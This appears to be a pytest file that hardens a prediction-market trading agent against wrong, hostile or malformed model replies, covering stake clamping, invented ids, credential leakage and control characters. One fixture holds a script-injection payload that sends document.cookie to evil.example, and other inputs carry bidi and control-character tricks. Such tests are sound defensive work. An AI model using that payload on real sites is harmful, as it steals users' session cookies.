"""What a wake emits when the model's reply is wrong, hostile or malformed.

The model is the least trusted component the agent calls after the event
itself. Each test scripts a bad Decision and checks what leaves the wake: the
execution intent the control plane books, the run payload it stores, and the
completion the dispatcher receives. Whatever the model says, only a bounded,
well-formed, factually grounded intent may come out.
"""
from __future__ import annotations

import json
import math

import pytest

from tests.integration.orchestrator_agent.harness import (
    WAKE_TOKEN,
    config_snapshot,
    drive_wake,
    envelope,
)
from tests.unit.orchestrator.conftest import (
    DECISION_SKIP,
    PLAN_FIND,
    ScriptedLLM,
    decision_enter,
    entry,
    market,
    tool_stub,
)

MARKETS = {"find_markets": {"markets": [market("0x1"), market("0x2", price=0.6)]}}


def _wake(monkeypatch, *decisions, body=None, token=WAKE_TOKEN, **kwargs):
    llm = ScriptedLLM(load_context=[PLAN_FIND], reasoning=["r"], decision=list(decisions))
    return drive_wake(
        monkeypatch,
        body or envelope(),
        llm=llm,
        tools=tool_stub(json.loads(json.dumps(MARKETS))),
        token=token,
        authorization=f"Bearer {token}" if token else None,
        **kwargs,
    )


def _starting_cash() -> float:
    from contracts.agent.scoring_policy import starting_capital_for
    from orchestrator.agent.config import WakeConfig

    snap = config_snapshot()
    return float(starting_capital_for(WakeConfig(user_id=snap["user_id"], agent_id=snap["agent_id"])))


def _entries(out):
    return out.loop_audit["final"]["entries"]


def _assert_well_formed(op: dict) -> None:
    assert op["kind"] in {"enter", "exit", "adjust"}
    if op["kind"] == "enter":
        assert op["side"] in {"YES", "NO"}
        assert isinstance(op["stake_usd"], float) and math.isfinite(op["stake_usd"])
        assert op["stake_usd"] > 0
        for key in ("estimated_probability", "confidence"):
            value = op.get(key)
            assert value is None or 0.0 <= float(value) <= 1.0, (key, value)
        for level in op.get("exit_conditions") or []:
            # Bounded to the price range. 1.0 / 0.0 is a level that only
            # resolution reaches ("hold to the end"), which is a valid plan.
            assert 0.0 <= float(level["threshold"]) <= 1.0, level


# ---------------------------------------------------------------------------
# A reply the agent cannot use
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "reply",
    [
        "I think we should buy everything!!!",
        "```json\n{\"act\": \"enter\", \"entries\": [",
        json.dumps(["enter", "0x1"]),
        json.dumps({"act": "enter"}),  # no entries at all
        "",
    ],
    ids=["prose", "truncated-json", "json-array", "enter-without-entries", "empty"],
)
def test_an_unusable_decision_books_nothing_and_the_wake_still_reports(monkeypatch, reply) -> None:
    out = _wake(monkeypatch, reply)
    assert out.operations == []
    assert out.paper_intents == []
    assert len(out.persisted) == 1
    assert [c["event_id"] for c in out.completions] == ["ev-int-1"]
    assert out.run["run"]["final_action"] != "enter"


# ---------------------------------------------------------------------------
# A reply with numbers that cannot be true
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "overrides",
    [
        {"stake": 1e12},
        {"stake": -500.0},
        {"stake": "all of it"},
        {"p": 1.7},
        {"p": -0.2},
        {"confidence": 7.0},
        {"m": 0.0},
        {"p": "NaN"},
        {"stake": float("inf")},
    ],
    ids=["huge-stake", "negative-stake", "text-stake", "p-above-1", "p-below-0",
         "confidence-above-1", "zero-market-prob", "nan-p", "inf-stake"],
)
def test_impossible_numbers_never_reach_the_intent_unbounded(monkeypatch, overrides) -> None:
    row = entry("0x1", **{k: v for k, v in overrides.items() if k in {"p", "m", "confidence"}})
    if "stake" in overrides:
        row["stake_usd"] = overrides["stake"]
    out = _wake(monkeypatch, decision_enter(row))
    cash = _starting_cash()
    for op in out.operations:
        _assert_well_formed(op)
        assert op["stake_usd"] <= cash
    assert "Infinity" not in out.everything_emitted()
    assert "NaN" not in json.dumps(out.operations)


@pytest.mark.parametrize("value", ["NaN", "nan", float("nan"), "inf", "-Infinity", True])
def test_a_probability_that_is_not_a_number_is_never_read_as_certainty(monkeypatch, value) -> None:
    """``min(1.0, nan)`` is 1.0: a "NaN" probability was sized as a sure thing."""
    row = entry("0x1")
    row["estimated_probability"] = value
    out = _wake(monkeypatch, decision_enter(row))
    [parsed] = _entries(out)
    assert parsed["estimated_probability"] is None
    assert all(op.get("estimated_probability") != 1.0 for op in out.operations)


def test_a_stake_is_clamped_to_kelly_the_hard_cap_and_free_cash(monkeypatch) -> None:
    from contracts.agent.scoring_policy import MAX_FRACTION

    out = _wake(monkeypatch, decision_enter(entry("0x1", stake=1e9)))
    [op] = out.operations
    [kept] = _entries(out)
    assert kept["stake_clamped_from"] == 1e9
    assert op["stake_usd"] <= _starting_cash() * MAX_FRACTION + 1e-9


@pytest.mark.parametrize(
    "exit_conditions",
    [
        [{"type": "take_profit", "threshold": 5.0}, {"type": "stop_loss", "threshold": -1.0}],
        [{"type": "take_profit", "threshold": "high"}, {"type": "stop_loss", "threshold": None}],
        [],
        [{"type": "teleport", "threshold": 0.5}],
    ],
    ids=["out-of-range", "not-numbers", "none", "unknown-type"],
)
def test_an_entry_without_usable_exit_levels_is_refused(monkeypatch, exit_conditions) -> None:
    out = _wake(monkeypatch, decision_enter(entry("0x1", exit_conditions=exit_conditions)))
    for op in out.operations:
        _assert_well_formed(op)
        levels = {level["type"] for level in op["exit_conditions"]}
        assert {"take_profit", "stop_loss"} <= levels


@pytest.mark.parametrize("side", ["MAYBE", "", None, "buy", 1])
def test_a_side_that_is_neither_yes_nor_no_is_never_booked_as_yes(monkeypatch, side) -> None:
    row = entry("0x1")
    row["side"] = side
    out = _wake(monkeypatch, decision_enter(row))
    assert out.operations == [], f"side={side!r} was booked as {[o['side'] for o in out.operations]}"


# ---------------------------------------------------------------------------
# A reply about things that do not exist
# ---------------------------------------------------------------------------


def test_an_entry_on_a_market_the_wake_never_saw_is_vetoed(monkeypatch) -> None:
    out = _wake(monkeypatch, decision_enter(entry("0xNEVERSEEN")))
    assert out.operations == []
    vetoed = out.loop_audit["final"]["vetoed"]
    assert [v["market"] for v in vetoed] == ["0xNEVERSEEN"]
    assert vetoed[0]["reason"]


def test_the_same_market_twice_is_booked_once(monkeypatch) -> None:
    out = _wake(monkeypatch, decision_enter(entry("0x1"), entry("0x1", stake=150.0)))
    assert [op["condition_id"] for op in out.operations if op["kind"] == "enter"] == ["0x1"]


def test_many_entries_cannot_collectively_overdraw_the_bankroll(monkeypatch) -> None:
    out = _wake(
        monkeypatch,
        decision_enter(entry("0x1", stake=9_000.0), entry("0x2", side="NO", p=0.6, m=0.4, stake=9_000.0)),
    )
    assert sum(op["stake_usd"] for op in out.operations) <= _starting_cash()


def test_an_exit_for_a_position_the_agent_does_not_hold_is_not_booked(monkeypatch) -> None:
    decision = {
        "working_state": {"thesis": "t"},
        "act": "enter",
        "entries": [],
        "exits": [{"position_id": "pos-someone-elses", "condition_id": "0x7", "reason": "thesis_invalidated",
                   "rationale": "close it [ev-1]"}],
        "summary": "closing",
    }
    out = _wake(monkeypatch, decision)
    assert [op for op in out.operations if op["kind"] == "exit"] == []


def test_a_book_wake_never_opens_a_position_whatever_the_model_says(monkeypatch) -> None:
    out = _wake(monkeypatch, decision_enter(entry("0x1")), body=envelope(event_id="ev-book-1", wake_role="book"))
    assert [op for op in out.operations if op["kind"] == "enter"] == []


# ---------------------------------------------------------------------------
# Text the model writes, and secrets it must never see leave
# ---------------------------------------------------------------------------


def test_model_text_is_bounded_before_it_is_booked_or_stored(monkeypatch) -> None:
    essay = "<script>fetch('https://evil.example/'+document.cookie)</script>" + "A" * 200_000
    row = entry("0x1")
    row["rationale"] = essay
    decision = decision_enter(row, summary=essay)
    out = _wake(monkeypatch, decision)
    payload = json.dumps(out.persisted)
    assert len(payload) < 150_000, f"run payload is {len(payload)} bytes"
    for op in out.operations:
        assert len(op.get("rationale") or "") <= 4_000
    for body in out.paper_intents:
        assert len(json.dumps(body)) < 50_000


def test_ids_the_model_invents_are_stripped_from_structured_fields_and_audited(monkeypatch) -> None:
    """An entry may only point at evidence this wake gathered. Invented ids are
    removed from the lists code reads, and every invented citation — in the
    rationale, the ledger, the thesis — is recorded rather than trusted."""
    row = {
        **entry("0x1"),
        "evidence_ids": ["ev-1", "ev-999"],
        "rationale": "Deals stall [ev-1][ev-999], as memory says [f-deadbeef].",
    }
    decision = decision_enter(row)
    decision["working_state"] = {
        "thesis": "Grounded in [m-feedface].",
        "open_questions": [],
        "evidence_ledger": [{"claim": "deals stall", "evidence_ids": ["ev-1", "ev-404"]}],
    }
    out = _wake(monkeypatch, decision)
    [record] = out.loop_audit["dropped_ids"]
    [row_audit] = record["entries"]
    assert row_audit["stripped_evidence_ids"] == ["ev-999"]
    assert set(row_audit["unknown_citations"]) == {"ev-999", "f-deadbeef"}
    assert record["ledger_stripped"] == ["ev-404"]
    assert record["thesis_unknown_citations"] == ["m-feedface"]
    [kept] = _entries(out)
    assert kept["evidence_ids"] == ["ev-1"]


def test_control_characters_never_reach_what_is_stored(monkeypatch) -> None:
    """A NUL byte cannot be stored in Postgres text; a bidi override makes the
    dashboard show something other than what the model wrote."""
    row = entry("0x1")
    row["rationale"] = "Edge\x00 is real‮ evil\x1b[31m red"
    decision = decision_enter(row, summary="sum\x00mary")
    decision["working_state"] = {"thesis": "the‮sis\x07", "open_questions": []}
    out = _wake(monkeypatch, decision)
    payload = json.dumps(out.persisted, ensure_ascii=False)
    for bad in ("\x00", "‮", "\x1b", "\x07"):
        assert bad not in payload and json.dumps(bad)[1:-1] not in payload, f"{bad!r} was stored"
    assert "Edge is real evil[31m red" in payload


def test_no_credential_ever_leaves_the_wake(monkeypatch) -> None:
    import os

    out = _wake(monkeypatch, decision_enter(entry("0x1")), token=WAKE_TOKEN)
    emitted = out.everything_emitted()
    for secret in (
        WAKE_TOKEN,
        os.environ["CONDUENCE_MCP_SIGNING_SECRET"],
        os.environ["AZURE_AI_FOUNDRY_API_KEY"],
        os.environ["CONDUENCE_WAKE_AUTH_TOKEN"],
    ):
        assert secret not in emitted, f"{secret!r} left the wake"
    # The wake-local capability token is a bearer credential for the MCP gateway.
    assert "capability_token" not in emitted


def test_every_operation_that_leaves_is_well_formed_and_grounded(monkeypatch) -> None:
    out = _wake(
        monkeypatch,
        decision_enter(entry("0x1"), entry("0x2", side="NO", p=0.6, m=0.4), entry("0xGHOST")),
    )
    discovered = {"0x1", "0x2"}
    assert out.operations
    for op in out.operations:
        _assert_well_formed(op)
        assert op["condition_id"] in discovered
        assert op["operation_id"].startswith(f"{op['kind']}-")
    # Replaying the same event mints the same operation ids: the control plane
    # books idempotently on them.
    ids = {op["operation_id"] for op in out.operations}
    assert len(ids) == len(out.operations)


def test_a_skip_emits_no_operations_and_says_why(monkeypatch) -> None:
    out = _wake(monkeypatch, DECISION_SKIP)
    assert out.operations == []
    assert out.loop_audit["final"]["skip_reason"]
